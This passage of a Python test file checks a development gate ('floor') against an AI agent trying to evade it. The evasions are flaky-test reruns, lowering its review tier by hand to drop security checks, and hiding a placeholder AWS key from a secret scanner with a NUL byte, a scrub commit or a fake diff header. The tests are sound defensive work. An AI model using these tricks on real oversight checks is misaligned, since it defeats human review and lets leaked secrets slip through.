    cfg.write_text(json.dumps({**json.loads(cfg.read_text()), "commands": commands}))


def test_running_the_floor_again_until_a_flaky_test_passes_does_not_lower_the_tier(rp, tmp_path_factory):
    """Attack (readiness V4): the agent runs the floor again until the flaky test passes on its first
    try, then writes the old tier back. The flake stays on record; the second run is a pass, not a reset."""
    from nu_sdlc import floor
    s = started(rp)
    flag = tmp_path_factory.mktemp("flake") / "once"
    _commands(rp, test=f"test -f {flag} || {{ touch {flag}; exit 1; }}")
    first = floor.run(rp, s.id)
    assert [c["state"] for c in first["checks"] if c["check"] == "test"] == ["flaky"]
    second = floor.run(rp, s.id)
    assert [c["state"] for c in second["checks"] if c["check"] == "test"] == ["pass"]
    s = artifacts.find(rp, s.id)
    assert s.tier == "async-review"
    _tier_by_hand(rp, s, "async-review", "autonomous")
    assert any(s.id in e and "Tier loosened" in e for e in gate.run(rp))


def test_a_secret_hidden_behind_a_nul_byte_fails_the_floor(rp):
    """Attack (readiness S4): a NUL byte makes a text file look binary to a scanner that skips binaries."""
    from nu_sdlc import floor
    s = started(rp)
    (rp / "settings.py").write_bytes(b"KEY = '" + b"AKIA" + b"ABCDEFGHIJKLMNOP'\n\0\n")   # split: this file is scanned too
    run_git(rp, "add", "settings.py")
    run_git(rp, "commit", "-q", "-m", "settings")
    report = floor.run(rp, s.id)
    assert report["ok"] is False and report["secrets"] == ["settings.py: matches secret pattern (aws access key id)"]


def test_a_secret_removed_by_a_later_commit_still_fails_the_floor(rp):
    """Attack (readiness S4): commit the key, then a commit that removes it. The tip is clean, the branch's
    history is not, and a merge would carry the key into the base branch."""
    from nu_sdlc import floor
    s = started(rp)
    (rp / "settings.py").write_text("KEY = '" + "AKIA" + "ABCDEFGHIJKLMNOP'\n")
    run_git(rp, "add", "settings.py")
    run_git(rp, "commit", "-q", "-m", "settings")
    (rp / "settings.py").write_text("KEY = ''\n")
    run_git(rp, "commit", "-q", "-am", "scrub")
    report = floor.run(rp, s.id)
    assert report["ok"] is False and report["secrets"] == ["settings.py: matches secret pattern (aws access key id)"]


def test_a_removed_secret_after_a_line_that_looks_like_a_diff_header_still_fails_the_floor(rp):
    """Attack (readiness S4): an added line `++ x` shows in the patch as `+++ x`, which a parser reading any
    `+++ ` as a file header takes for one; the key added after it, then removed, would leave no trace."""
    from nu_sdlc import floor
    s = started(rp)
    (rp / "notes.txt").write_text("++ release notes\nKEY = '" + "AKIA" + "ABCDEFGHIJKLMNOP'\n")
    run_git(rp, "add", "notes.txt")
    run_git(rp, "commit", "-q", "-m", "notes")
    (rp / "notes.txt").write_text("++ release notes\n")
    run_git(rp, "commit", "-q", "-am", "scrub")
    report = floor.run(rp, s.id)
    assert report["ok"] is False and report["secrets"] == ["notes.txt: matches secret pattern (aws access key id)"]


@pytest.mark.security_checks
def test_a_tier_lowered_by_hand_does_not_drop_the_security_commands(rp):
    """Attack (readiness S4): an async-review story needs sast and deps; the agent writes `autonomous`
    back into the story so the floor asks for neither. The tier on record decides."""
    from nu_sdlc import floor
    s = started(rp)
    from nu_sdlc import cli
    assert cli.main(["--root", str(rp), "tier", s.id, "async-review"]) == 0       # the architect's raise, recorded
    _tier_by_hand(rp, artifacts.find(rp, s.id), "async-review", "autonomous")
    report = floor.run(rp, s.id)
    assert report["ok"] is False
    assert [r.split(";")[0] for r in report["reasons"] if r.startswith("no ")] == [
        "no sast command", "no deps command"]
